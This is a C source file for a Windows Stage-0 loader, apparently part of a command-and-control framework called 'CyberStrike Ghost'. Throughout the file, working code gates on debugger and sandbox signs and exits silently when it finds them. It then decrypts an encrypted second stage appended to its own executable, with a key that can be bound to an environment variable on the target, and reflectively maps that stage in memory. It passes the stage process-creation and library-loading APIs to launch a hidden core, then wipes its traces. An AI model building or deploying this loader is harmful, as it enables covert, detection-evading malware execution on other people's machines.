/*
 * CyberStrike Ghost Stage-0 native loader (Windows x64, C + WinAPI/BCrypt).
 *
 * Two operating modes:
 *
 * 1. Legacy lab mode: stage0.exe <sealed-blob> <key-hex>
 *    AES-256-GCM decrypts a sealed PIC blob and calls it directly (returns its
 *    exit code). Kept for the existing Wine loader test.
 *
 * 2. Packaged Ghost chain mode (built with -DCS_GHOST_PACKAGED and a generated
 *    ghost_config.c): stage0.exe [--ghost]
 *    - environment gate (debugger / remote debugger / CPU / memory; silent
 *      exit when signs are present)
 *    - locates the appended Ghost package ([header][sealed Stage-1][sealed
 *      Go Ghost core][footer]) in its own executable
 *    - derives the master key from the target environment variable when
 *      environment-bound, or uses the build-time lab key otherwise
 *    - derives K1/K2, decrypts the native Stage-1 PE in memory, maps its
 *      sections W^X (RX/RW, never RWX), applies base relocations and rejects
 *      images with static imports
 *    - calls Stage-1 with a function table + the K2 key + sealed core; Stage-1
 *      decrypts, stages and launches the Go Ghost core
 *    - wipes keys, package, and the mapped Stage-1 before returning.
 *
 * Build (legacy lab): ./scripts/build-ghost-stage0.sh
 * Packaged builds are produced by `c2ctl build --ghost-native` (internal/ghostbuild).
 */
#include <windows.h>
#include <bcrypt.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "../common/ghost_abi.h"

#ifndef WC_ERR_INVALID_CHARS
#define WC_ERR_INVALID_CHARS 0x00000080
#endif

#define STAGE0_AAD CS_GHOST_AAD_STAGE1
#define STAGE0_NONCE 12
#define STAGE0_TAG 16
#define STAGE0_MAX_IMAGE (64ULL << 20)

#ifdef CS_GHOST_PACKAGED
extern const unsigned char cs_ghost_master_key[32];
extern const int cs_ghost_env_bound;
extern const char cs_ghost_env_name_utf8[];
extern const wchar_t cs_ghost_env_name_w[];
#endif

static int hex_nibble(char c) {
    if (c >= '0' && c <= '9') return c - '0';
    if (c >= 'a' && c <= 'f') return c - 'a' + 10;
    if (c >= 'A' && c <= 'F') return c - 'A' + 10;
    return -1;
}

static int parse_hex(const char *hex, unsigned char *out, size_t out_len) {
    if (!hex || strlen(hex) != out_len * 2) return 0;
    for (size_t i = 0; i < out_len; i++) {
        int hi = hex_nibble(hex[i * 2]);
        int lo = hex_nibble(hex[i * 2 + 1]);
        if (hi < 0 || lo < 0) return 0;
        out[i] = (unsigned char)((hi << 4) | lo);
    }
    return 1;
}

static int environment_gate(void) {
    if (IsDebuggerPresent()) return 0;
    BOOL remote = FALSE;
    if (CheckRemoteDebuggerPresent(GetCurrentProcess(), &remote) && remote) return 0;
    SYSTEM_INFO si;
    GetSystemInfo(&si);
    if (si.dwNumberOfProcessors == 0) return 0;
    MEMORYSTATUSEX ms;
    ms.dwLength = sizeof(ms);
    if (GlobalMemoryStatusEx(&ms) && ms.ullTotalPhys < (128ULL << 20)) return 0;
    return 1;
}

static int load_file(const char *path, unsigned char **data, DWORD *size) {
    FILE *f = fopen(path, "rb");
    if (!f) return 0;
    if (fseek(f, 0, SEEK_END) != 0) { fclose(f); return 0; }
    long n = ftell(f);
    if (n <= (long)(STAGE0_NONCE + STAGE0_TAG) || n > (64L << 20)) { fclose(f); return 0; }
    rewind(f);
    unsigned char *buf = (unsigned char *)malloc((size_t)n);
    if (!buf) { fclose(f); return 0; }
    if (fread(buf, 1, (size_t)n, f) != (size_t)n) { free(buf); fclose(f); return 0; }
    fclose(f);
    *data = buf;
    *size = (DWORD)n;
    return 1;
}

static int decrypt_aes_gcm(const unsigned char *key, const unsigned char *blob, DWORD blob_len,
                           const char *aad, ULONG aad_len,
                           unsigned char **plain, DWORD *plain_len) {
    if (blob_len <= STAGE0_NONCE + STAGE0_TAG) return 0;
    const unsigned char *nonce = blob;
    const unsigned char *tag = blob + STAGE0_NONCE;
    const unsigned char *ct = blob + STAGE0_NONCE + STAGE0_TAG;
    ULONG ct_len = blob_len - STAGE0_NONCE - STAGE0_TAG;

    BCRYPT_ALG_HANDLE alg = NULL;
    BCRYPT_KEY_HANDLE hkey = NULL;
    int ok = 0;
    if (!BCRYPT_SUCCESS(BCryptOpenAlgorithmProvider(&alg, BCRYPT_AES_ALGORITHM, NULL, 0))) goto done;
    if (!BCRYPT_SUCCESS(BCryptSetProperty(alg, BCRYPT_CHAINING_MODE,
            (PUCHAR)BCRYPT_CHAIN_MODE_GCM, sizeof(BCRYPT_CHAIN_MODE_GCM), 0))) goto done;
    if (!BCRYPT_SUCCESS(BCryptGenerateSymmetricKey(alg, &hkey, NULL, 0,
            (PUCHAR)key, 32, 0))) goto done;
    unsigned char *out = (unsigned char *)malloc(ct_len ? ct_len : 1);
    if (!out) goto done;
    BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO info;
    BCRYPT_INIT_AUTH_MODE_INFO(info);
    info.pbNonce = (PUCHAR)nonce;
    info.cbNonce = STAGE0_NONCE;
    info.pbTag = (PUCHAR)tag;
    info.cbTag = STAGE0_TAG;
    info.pbAuthData = (PUCHAR)aad;
    info.cbAuthData = aad_len;
    ULONG got = 0;
    NTSTATUS st = BCryptDecrypt(hkey, (PUCHAR)ct, ct_len, &info, NULL, 0, out, ct_len, &got, 0);
    if (!BCRYPT_SUCCESS(st)) { free(out); goto done; }
    *plain = out;
    *plain_len = (DWORD)got;
    ok = 1;
done:
    if (hkey) BCryptDestroyKey(hkey);
    if (alg) BCryptCloseAlgorithmProvider(alg, 0);
    return ok;
}

#ifdef CS_GHOST_PACKAGED

static void ghost_wipe(void *ptr, size_t n) {
    volatile unsigned char *p = (volatile unsigned char *)ptr;
    while (n--) *p++ = 0;
}

static int bcrypt_sha256_parts(const unsigned char *p1, size_t n1,
                               const unsigned char *p2, size_t n2,
                               const unsigned char *p3, size_t n3,
                               const unsigned char *p4, size_t n4,
                               unsigned char out[32]) {
    BCRYPT_ALG_HANDLE alg = NULL;
    BCRYPT_HASH_HANDLE hash = NULL;
    int ok = 0;
    if (!BCRYPT_SUCCESS(BCryptOpenAlgorithmProvider(&alg, BCRYPT_SHA256_ALGORITHM, NULL, 0))) goto done;
    if (!BCRYPT_SUCCESS(BCryptCreateHash(alg, &hash, NULL, 0, NULL, 0, 0))) goto done;
#define GHOST_HASH_PART(ptr, len) do { \
        if ((ptr) && (len) && !BCRYPT_SUCCESS(BCryptHashData(hash, (PUCHAR)(ptr), (ULONG)(len), 0))) goto done; \
    } while (0)
    GHOST_HASH_PART(p1, n1);
    GHOST_HASH_PART(p2, n2);
    GHOST_HASH_PART(p3, n3);
    GHOST_HASH_PART(p4, n4);
#undef GHOST_HASH_PART
    if (!BCRYPT_SUCCESS(BCryptFinishHash(hash, out, 32, 0))) goto done;
    ok = 1;
done:
    if (hash) BCryptDestroyHash(hash);
    if (alg) BCryptCloseAlgorithmProvider(alg, 0);
    return ok;
}

static int ghost_derive_key(const unsigned char master[32], const char *label, unsigned char out[32]) {
    return bcrypt_sha256_parts((const unsigned char *)label, strlen(label),
                               (const unsigned char *)"\0", 1,
                               master, 32, NULL, 0, out);
}

static int ghost_derive_master(unsigned char out[32]) {
    if (!cs_ghost_env_bound) {
        memcpy(out, cs_ghost_master_key, 32);
        return 1;
    }
    wchar_t wvalue[1024];
    DWORD n = GetEnvironmentVariableW(cs_ghost_env_name_w, wvalue, 1024);
    if (n == 0 || n >= 1024) return 0;
    char utf8[3072];
    int m = WideCharToMultiByte(CP_UTF8, WC_ERR_INVALID_CHARS, wvalue, (int)n, utf8, sizeof(utf8), NULL, NULL);
    if (m <= 0) return 0;
    int ok = bcrypt_sha256_parts((const unsigned char *)"cyberstrike-ghost-key-v1|", sizeof("cyberstrike-ghost-key-v1|") - 1,
                                 (const unsigned char *)cs_ghost_env_name_utf8, strlen(cs_ghost_env_name_utf8),
                                 (const unsigned char *)"|", 1,
                                 (const unsigned char *)utf8, (size_t)m, out);
    ghost_wipe(wvalue, sizeof(wvalue));
    ghost_wipe(utf8, sizeof(utf8));
    return ok;
}

/* Reads the appended Ghost package from our own executable image. */
static int ghost_read_package(unsigned char **pkg_out, size_t *len_out) {
    wchar_t self[2048];
    DWORD n = GetModuleFileNameW(NULL, self, 2048);
    if (n == 0 || n >= 2048) return 0;
    HANDLE f = CreateFileW(self, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                           NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (f == INVALID_HANDLE_VALUE) return 0;
    LARGE_INTEGER size;
    if (!GetFileSizeEx(f, &size) || size.QuadPart < (LONGLONG)(sizeof(ghost_pkg_header_t) + sizeof(ghost_pkg_footer_t))) {
        CloseHandle(f);
        return 0;
    }
    ULONGLONG file_size = (ULONGLONG)size.QuadPart;
    LARGE_INTEGER off;
    off.QuadPart = size.QuadPart - (LONGLONG)sizeof(ghost_pkg_footer_t);
    ghost_pkg_footer_t footer;
    DWORD got = 0;
    if (!SetFilePointerEx(f, off, NULL, FILE_BEGIN) ||
        !ReadFile(f, &footer, sizeof(footer), &got, NULL) || got != sizeof(footer) ||
        memcmp(footer.magic, CS_GHOST_FOOTER_MAGIC, 8) != 0 ||
        footer.version != CS_GHOST_PKG_VERSION ||
        footer.pkg_size < sizeof(ghost_pkg_header_t) ||
        footer.pkg_size > CS_GHOST_MAX_PACKAGE ||
        footer.pkg_offset > file_size ||
        footer.pkg_size > file_size - footer.pkg_offset ||
        footer.pkg_offset + footer.pkg_size != file_size - sizeof(ghost_pkg_footer_t)) {
        CloseHandle(f);
        return 0;
    }
    unsigned char *buf = (unsigned char *)VirtualAlloc(NULL, (SIZE_T)footer.pkg_size,
                                                       MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!buf) { CloseHandle(f); return 0; }
    off.QuadPart = (LONGLONG)footer.pkg_offset;
    if (!SetFilePointerEx(f, off, NULL, FILE_BEGIN)) {
        VirtualFree(buf, 0, MEM_RELEASE);
        CloseHandle(f);
        return 0;
    }
    ULONGLONG total = 0;
    while (total < footer.pkg_size) {
        DWORD chunk = (DWORD)((footer.pkg_size - total) > (1u << 20) ? (1u << 20) : (footer.pkg_size - total));
        DWORD r = 0;
        if (!ReadFile(f, buf + total, chunk, &r, NULL) || r != chunk) {
            ghost_wipe(buf, (size_t)footer.pkg_size);
            VirtualFree(buf, 0, MEM_RELEASE);
            CloseHandle(f);
            return 0;
        }
        total += r;
    }
    CloseHandle(f);
    *pkg_out = buf;
    *len_out = (size_t)footer.pkg_size;
    return 1;
}

typedef struct ghost_mapped_pe {
    unsigned char *base;
    DWORD size;
    void *entry;
} ghost_mapped_pe_t;

static DWORD ghost_section_protect(DWORD ch) {
    int exec = (ch & IMAGE_SCN_MEM_EXECUTE) != 0;
    int write = (ch & IMAGE_SCN_MEM_WRITE) != 0;
    if (exec && write) return 0; /* enforce W^X */
    if (exec) return PAGE_EXECUTE_READ;
    if (write) return PAGE_READWRITE;
    return PAGE_READONLY;
}

static int ghost_has_imports(const unsigned char *image, DWORD image_len,
                             const IMAGE_DATA_DIRECTORY *dir) {
    if (dir->VirtualAddress == 0 || dir->Size == 0) return 0;
    if (dir->VirtualAddress > image_len || dir->Size > image_len - dir->VirtualAddress) return 1;
    if (dir->Size < sizeof(IMAGE_IMPORT_DESCRIPTOR)) return 1;
    const IMAGE_IMPORT_DESCRIPTOR *d = (const IMAGE_IMPORT_DESCRIPTOR *)(image + dir->VirtualAddress);
    DWORD count = dir->Size / (DWORD)sizeof(IMAGE_IMPORT_DESCRIPTOR);
    if (count > 64) count = 64;
    for (DWORD i = 0; i < count; i++) {
        if (d[i].Name != 0 || d[i].FirstThunk != 0 || d[i].OriginalFirstThunk != 0) return 1;
    }
    return 0;
}

static int ghost_apply_relocations(unsigned char *base, DWORD imageSize, uint64_t delta,
                                   const IMAGE_DATA_DIRECTORY *dir) {
    if (delta == 0) return 1;
    if (dir->VirtualAddress == 0 || dir->Size == 0) return 1; /* pure RIP-relative image */
    if (dir->VirtualAddress > imageSize || dir->Size > imageSize - dir->VirtualAddress) return 0;
    DWORD off = 0;
    while (off + sizeof(IMAGE_BASE_RELOCATION) <= dir->Size) {
        const IMAGE_BASE_RELOCATION *block = (const IMAGE_BASE_RELOCATION *)(base + dir->VirtualAddress + off);
        if (block->SizeOfBlock < sizeof(IMAGE_BASE_RELOCATION) || block->SizeOfBlock > dir->Size - off) return 0;
        DWORD count = (block->SizeOfBlock - (DWORD)sizeof(IMAGE_BASE_RELOCATION)) / sizeof(WORD);
        const WORD *entries = (const WORD *)((const unsigned char *)block + sizeof(IMAGE_BASE_RELOCATION));
        for (DWORD i = 0; i < count; i++) {
            WORD type = entries[i] >> 12;
            WORD rvaOff = entries[i] & 0x0fff;
            if (type == IMAGE_REL_BASED_ABSOLUTE) continue;
            uint64_t rva = (uint64_t)block->VirtualAddress + rvaOff;
            if (type == IMAGE_REL_BASED_DIR64) {
                if (rva > imageSize || sizeof(uint64_t) > imageSize - rva) return 0;
                uint64_t *slot = (uint64_t *)(base + rva);
                *slot += delta;
                continue;
            }
            return 0; /* unsupported relocation type */
        }
        off += block->SizeOfBlock;
    }
    return 1;
}

static int ghost_map_stage1(const unsigned char *image, DWORD image_len, ghost_mapped_pe_t *out) {
    if (image_len < sizeof(IMAGE_DOS_HEADER)) return 0;
    const IMAGE_DOS_HEADER *dos = (const IMAGE_DOS_HEADER *)image;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE || dos->e_lfanew <= 0) return 0;
    DWORD pe_off = (DWORD)dos->e_lfanew;
    if (pe_off > image_len || image_len - pe_off < sizeof(IMAGE_NT_HEADERS64)) return 0;
    const IMAGE_NT_HEADERS64 *nt = (const IMAGE_NT_HEADERS64 *)(image + pe_off);
    if (nt->Signature != IMAGE_NT_SIGNATURE || nt->FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64 ||
        nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) return 0;
    DWORD image_size = nt->OptionalHeader.SizeOfImage;
    DWORD headers_size = nt->OptionalHeader.SizeOfHeaders;
    WORD nsec = nt->FileHeader.NumberOfSections;
    if (image_size == 0 || image_size > STAGE0_MAX_IMAGE || headers_size < pe_off + sizeof(IMAGE_NT_HEADERS64) ||
        headers_size > image_len || headers_size > image_size || nsec == 0 || nsec > 64) return 0;
    const IMAGE_SECTION_HEADER *sections = (const IMAGE_SECTION_HEADER *)(image + pe_off + sizeof(IMAGE_NT_HEADERS64));
    if ((const unsigned char *)(sections + nsec) > image + image_len) return 0;
    if ((const unsigned char *)(sections + nsec) > image + headers_size) return 0;
    if (nt->OptionalHeader.AddressOfEntryPoint == 0 || nt->OptionalHeader.AddressOfEntryPoint >= image_size) return 0;

    unsigned char *base = (unsigned char *)VirtualAlloc((LPVOID)(uintptr_t)nt->OptionalHeader.ImageBase,
                                                        image_size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!base) {
        base = (unsigned char *)VirtualAlloc(NULL, image_size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    }
    if (!base) return 0;
    memcpy(base, image, headers_size);
    for (WORD i = 0; i < nsec; i++) {
        const IMAGE_SECTION_HEADER *sec = &sections[i];
        DWORD va = sec->VirtualAddress;
        DWORD raw_size = sec->SizeOfRawData;
        DWORD raw_ptr = sec->PointerToRawData;
        DWORD vsize = sec->Misc.VirtualSize;
        DWORD map_size = vsize > raw_size ? vsize : raw_size;
        if (va >= image_size || map_size > image_size - va) { VirtualFree(base, 0, MEM_RELEASE); return 0; }
        if (raw_size > 0) {
            if (raw_ptr > image_len || raw_size > image_len - raw_ptr) { VirtualFree(base, 0, MEM_RELEASE); return 0; }
            DWORD copy = raw_size;
            if (copy > image_size - va) copy = image_size - va;
            memcpy(base + va, image + raw_ptr, copy);
        }
        DWORD prot = ghost_section_protect(sec->Characteristics);
        if (prot == 0) { ghost_wipe(base, image_size); VirtualFree(base, 0, MEM_RELEASE); return 0; }
    }
    if (ghost_has_imports(base, image_size, &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT])) {
        ghost_wipe(base, image_size);
        VirtualFree(base, 0, MEM_RELEASE);
        return 0;
    }
    uint64_t delta = (uint64_t)(uintptr_t)base - (uint64_t)nt->OptionalHeader.ImageBase;
    if (!ghost_apply_relocations(base, image_size, delta,
                                 &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC])) {
        ghost_wipe(base, image_size);
        VirtualFree(base, 0, MEM_RELEASE);
        return 0;
    }
    for (WORD i = 0; i < nsec; i++) {
        const IMAGE_SECTION_HEADER *sec = &sections[i];
        DWORD map_size = sec->Misc.VirtualSize > sec->SizeOfRawData ? sec->Misc.VirtualSize : sec->SizeOfRawData;
        if (map_size == 0) continue;
        DWORD prot = ghost_section_protect(sec->Characteristics);
        DWORD old = 0;
        if (!VirtualProtect(base + sec->VirtualAddress, map_size, prot, &old)) {
            ghost_wipe(base, image_size);
            VirtualFree(base, 0, MEM_RELEASE);
            return 0;
        }
    }
    out->base = base;
    out->size = image_size;
    out->entry = base + nt->OptionalHeader.AddressOfEntryPoint;
    return 1;
}

static void ghost_unmap_pe(ghost_mapped_pe_t *m) {
    if (!m || !m->base) return;
    DWORD old = 0;
    /* Sections were switched to RX/R/RW; restore write access before wiping
     * code/data pages so cleanup cannot fault. */
    VirtualProtect(m->base, m->size, PAGE_READWRITE, &old);
    ghost_wipe(m->base, m->size);
    VirtualFree(m->base, 0, MEM_RELEASE);
    m->base = NULL;
    m->size = 0;
    m->entry = NULL;
}

static int ghost_run_packaged(void) {
    if (!environment_gate()) return 0;
    unsigned char master[32], k1[32], k2[32];
    ghost_wipe(master, sizeof(master));
    ghost_wipe(k1, sizeof(k1));
    ghost_wipe(k2, sizeof(k2));
    if (!ghost_derive_master(master)) return 0; /* environment binding mismatch: silent exit */
    int rc = 1;
    unsigned char *pkg = NULL;
    size_t pkg_len = 0;
    unsigned char *stage1_plain = NULL;
    DWORD stage1_len = 0;
    ghost_mapped_pe_t mapped;
    memset(&mapped, 0, sizeof(mapped));
    if (!ghost_derive_key(master, "cyberstrike/ghost/stage1/v1", k1) ||
        !ghost_derive_key(master, "cyberstrike/ghost/core/v1", k2)) goto cleanup;
    if (!ghost_read_package(&pkg, &pkg_len)) goto cleanup;
    if (pkg_len < sizeof(ghost_pkg_header_t)) goto cleanup;
    const ghost_pkg_header_t *hdr = (const ghost_pkg_header_t *)pkg;
    if (memcmp(hdr->magic, CS_GHOST_PKG_MAGIC, 8) != 0 || hdr->version != CS_GHOST_PKG_VERSION) goto cleanup;
    if (hdr->stage1_off > pkg_len || hdr->stage1_len > pkg_len - hdr->stage1_off ||
        hdr->stage1_len <= STAGE0_NONCE + STAGE0_TAG || hdr->stage1_len > 0x7fffffffULL) goto cleanup;
    if (hdr->core_off > pkg_len || hdr->core_len > pkg_len - hdr->core_off ||
        hdr->core_len <= STAGE0_NONCE + STAGE0_TAG || hdr->core_len > 0x7fffffffULL) goto cleanup;
    if (!decrypt_aes_gcm(k1, pkg + hdr->stage1_off, (DWORD)hdr->stage1_len,
                         STAGE0_AAD, (ULONG)(sizeof(STAGE0_AAD) - 1),
                         &stage1_plain, &stage1_len)) goto cleanup;
    ghost_wipe(pkg + hdr->stage1_off, (size_t)hdr->stage1_len);
    if (!ghost_map_stage1(stage1_plain, stage1_len, &mapped)) goto cleanup;
    ghost_wipe(stage1_plain, stage1_len);
    free(stage1_plain);
    stage1_plain = NULL;
    stage1_len = 0;

    ghost_stage1_api_t api;
    api.VirtualAlloc = VirtualAlloc;
    api.VirtualFree = VirtualFree;
    api.BCryptOpenAlgorithmProvider = BCryptOpenAlgorithmProvider;
    api.BCryptSetProperty = BCryptSetProperty;
    api.BCryptGenerateSymmetricKey = BCryptGenerateSymmetricKey;
    api.BCryptDecrypt = BCryptDecrypt;
    api.BCryptDestroyKey = BCryptDestroyKey;
    api.BCryptCloseAlgorithmProvider = BCryptCloseAlgorithmProvider;
    api.GetTempPathW = GetTempPathW;
    api.GetTempFileNameW = GetTempFileNameW;
    api.CreateFileW = CreateFileW;
    api.WriteFile = WriteFile;
    api.FlushFileBuffers = FlushFileBuffers;
    api.CloseHandle = CloseHandle;
    api.DeleteFileW = DeleteFileW;
    api.MoveFileExW = MoveFileExW;
    api.CreateProcessW = CreateProcessW;
    api.GetLastError = GetLastError;
    api.Sleep = Sleep;
    api.VirtualProtect = VirtualProtect;
    api.FlushInstructionCache = FlushInstructionCache;
    api.LoadLibraryA = LoadLibraryA;
    api.GetProcAddress = GetProcAddress;
    api.CreateThread = CreateThread;
    api.GetCurrentProcess = GetCurrentProcess;
    api.VirtualQuery = VirtualQuery;

    ghost_stage1_request_t req;
    req.core_blob = pkg + hdr->core_off;
    req.core_len = hdr->core_len;
    req.core_key = k2;
    req.flags = 0;
    req.reserved = 0;
    rc = ((ghost_stage1_entry_t)mapped.entry)(&api, &req);

cleanup:
    if (stage1_plain) {
        ghost_wipe(stage1_plain, stage1_len);
        free(stage1_plain);
    }
    ghost_unmap_pe(&mapped);
    if (pkg) {
        ghost_wipe(pkg, pkg_len);
        VirtualFree(pkg, 0, MEM_RELEASE);
    }
    ghost_wipe(master, sizeof(master));
    ghost_wipe(k1, sizeof(k1));
    ghost_wipe(k2, sizeof(k2));
    /* Packaged Ghost failures are silent: environment binding mismatch,
     * tampering, and launch failures all exit 0 with no diagnostic output. */
    (void)rc;
    return 0;
}

#endif /* CS_GHOST_PACKAGED */

int main(int argc, char **argv) {
    if (argc == 1 || (argc == 2 && strcmp(argv[1], "--ghost") == 0)) {
#ifdef CS_GHOST_PACKAGED
        return ghost_run_packaged();
#else
        fprintf(stderr, "usage: %s <sealed-blob> <key-hex>\n", argv[0]);
        return 2;
#endif
    }
    if (!environment_gate()) {
        /* Silent benign exit when analysis/debugger signs are present. */
        return 0;
    }
    if (argc != 3) {
        fprintf(stderr, "usage: %s <sealed-blob> <key-hex>\n", argv[0]);
        return 2;
    }
    unsigned char key[32];
    if (!parse_hex(argv[2], key, sizeof(key))) {
        fprintf(stderr, "stage0: bad key hex\n");
        return 2;
    }
    unsigned char *blob = NULL;
    DWORD blob_len = 0;
    if (!load_file(argv[1], &blob, &blob_len)) {
        fprintf(stderr, "stage0: cannot read sealed blob\n");
        return 1;
    }
    unsigned char *plain = NULL;
    DWORD plain_len = 0;
    int ok = decrypt_aes_gcm(key, blob, blob_len, STAGE0_AAD, (ULONG)(sizeof(STAGE0_AAD) - 1), &plain, &plain_len);
    SecureZeroMemory(key, sizeof(key));
    SecureZeroMemory(blob, blob_len);
    free(blob);
    if (!ok || plain_len == 0) {
        fprintf(stderr, "stage0: decrypt/authentication failed\n");
        return 1;
    }
    void *mem = VirtualAlloc(NULL, plain_len, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!mem) {
        SecureZeroMemory(plain, plain_len);
        free(plain);
        return 1;
    }
    memcpy(mem, plain, plain_len);
    SecureZeroMemory(plain, plain_len);
    free(plain);
    DWORD old = 0;
    if (!VirtualProtect(mem, plain_len, PAGE_EXECUTE_READ, &old)) {
        SecureZeroMemory(mem, plain_len);
        VirtualFree(mem, 0, MEM_RELEASE);
        return 1;
    }
    typedef int (*stage1_entry_t)(void);
    int rc = ((stage1_entry_t)mem)();
    VirtualProtect(mem, plain_len, PAGE_READWRITE, &old);
    SecureZeroMemory(mem, plain_len);
    VirtualFree(mem, 0, MEM_RELEASE);
    return rc;
}
